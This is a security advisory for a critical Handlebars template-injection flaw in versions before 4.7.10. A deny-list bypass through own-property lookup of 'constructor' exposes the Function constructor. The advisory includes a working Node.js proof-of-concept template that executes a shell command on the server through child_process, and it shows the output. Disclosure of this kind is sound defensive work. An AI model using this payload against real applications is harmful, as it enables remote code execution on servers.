---
id: "ghsa-p8wg-vrv2-v86f"
title: "GHSA-p8wg-vrv2-v86f: Handlebars: JavaScript Injection via Own Property Check Bypass"
aliases:
  - "GHSA-p8wg-vrv2-v86f"
  - "CVE-2026-106445"
order: 79738991
ghsa:
  id: "GHSA-p8wg-vrv2-v86f"
  severity: "CRITICAL"
  published: "2026-10-08T17:52:26Z"
  modified: "2026-10-12T14:33:16Z"
  ecosystems:
    - "npm"
  packages:
    - "handlebars"
  cwes:
    - "CWE-1289"
    - "CWE-184"
---

# GHSA-p8wg-vrv2-v86f: Handlebars: JavaScript Injection via Own Property Check Bypass

| Field | Value |
| --- | --- |
| Advisory | GHSA-p8wg-vrv2-v86f |
| Aliases | CVE-2026-106445 |
| GitHub severity | CRITICAL |
| CVSS_V4 | `CVSS:4.0/AV:N/AC:L/AT:P/PR:N/UI:N/VC:H/VI:H/VA:H/SC:N/SI:N/SA:N` |
| Weaknesses | [CWE-1289](https://cwe.mitre.org/data/definitions/1289.html), [CWE-184](https://cwe.mitre.org/data/definitions/184.html) |
| Published | 2026-10-08T17:52:26Z |
| Modified | 2026-10-12T14:33:16Z |
| Reviewed by GitHub | 2026-10-08T17:52:26Z |
| Published by NVD | 2026-10-06T20:17:26Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | handlebars | introduced 3.0.0, fixed 4.7.10 | \<= 4.7.9 |

## Details

#### Summary

Handlebars can expose the `Function` constructor despite its prototype-access deny list. When a template reaches `Function.prototype`, its own `constructor` property is returned before the deny list is checked. An attacker who can render a controlled template with `allowProtoMethodsByDefault: true` can inject and execute arbitrary JavaScript, leading to Remote Code Execution on the server.

#### Description

`lookupProperty` trusts own properties:

```js
if (Object.prototype.hasOwnProperty.call(parent, propertyName)) {
  return result;
}
```

Normally, prototype-derived values reach `resultIsAllowed`, which blocks dangerous method names such as `constructor`. However, `constructor` is itself an own property of prototype objects:

```js
Function.prototype.constructor === Function;
String.prototype.constructor === String;
Object.prototype.constructor === Object;
```

As a result, once a template reaches `Function.prototype`, looking up `constructor` returns `Function` without consulting the deny list.

#### Proof of Concept

An attacker needs to reach any prototype object where constructor is an own property, then access constructor to obtain Function. The shortest path requires only an accessible function in the template context:

1. Access a function's prototype: {{lookup myFunction "proto"}} resolves to Function.prototype. The proto property is not in the deny list and is permitted when allowProtoMethodsByDefault is true (since the result is a function).
2. Access constructor via own property bypass: {{lookup (lookup myFunction "\_\_proto__") "constructor"}} resolves to Function. Because Function.prototype.constructor is an own property of Function.prototype, hasOwnProperty returns true and lookupProperty returns the value without calling resultIsAllowed. The deny list entry constructor: false is never evaluated.
3. Construct and execute arbitrary code: The attacker uses Function to create a function with attacker-controlled body content and triggers its execution through Handlebars' template rendering mechanics (e.g., #with calling functions, lambda processing, or #each iteration combined with apply).

```javascript
const Handlebars = require('handlebars');

// constructor deny list bypass via hasOwnProperty check in lookupProperty
const template = Handlebars.compile(
    // construct code array from template string literal
    '{{#with a}}' +
      '{{lookup "" (push "return process.mainModule.require(\'child_process\').execSync(\'id\').toString()")}}' +
      '{{lookup "" (pop)}}' +
      '{{lookup "" (shift)}}' +
    '{{/with}}' +

    // access Function via own property bypass on Function.prototype.constructor
    '{{lookup "" (@root.a.push (lookup (lookup fn "__proto__") "constructor"))}}' +

    // #each sets depth0=Function without calling it, apply avoids hash body
    '{{#each @root}}{{#if @index}}{{else}}' +
      '{{#with (this.apply null @root.a)}}{{this}}{{/with}}' +
    '{{/if}}{{/each}}'
);

const result = template(
    { fn: function(){}, a: [0] },
    { allowProtoMethodsByDefault: true }
);

console.log(result.trim());

// output: uid=1000(node) gid=1000(node) groups=1000(node)
```

#### Workarounds

Do not set `allowProtoMethodsByDefault: true` when compiling untrusted templates with untrusted data.

If you are using packages like [hbs](https://www.npmjs.com/package/hbs) which set `allowProtoMethodsByDefault: true` by default, you have to update Handlebars to the latest version.

## References

- WEB: <https://github.com/handlebars-lang/handlebars.js/security/advisories/GHSA-p8wg-vrv2-v86f>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-106445>
- WEB: <https://github.com/handlebars-lang/handlebars.js/pull/2185>
- WEB: <https://github.com/handlebars-lang/handlebars.js/commit/ceec388abe1d1aac8f6369860d5f390fa71ef4fa>
- PACKAGE: <https://github.com/handlebars-lang/handlebars.js>
- WEB: <https://github.com/handlebars-lang/handlebars.js/releases/tag/v4.7.10>
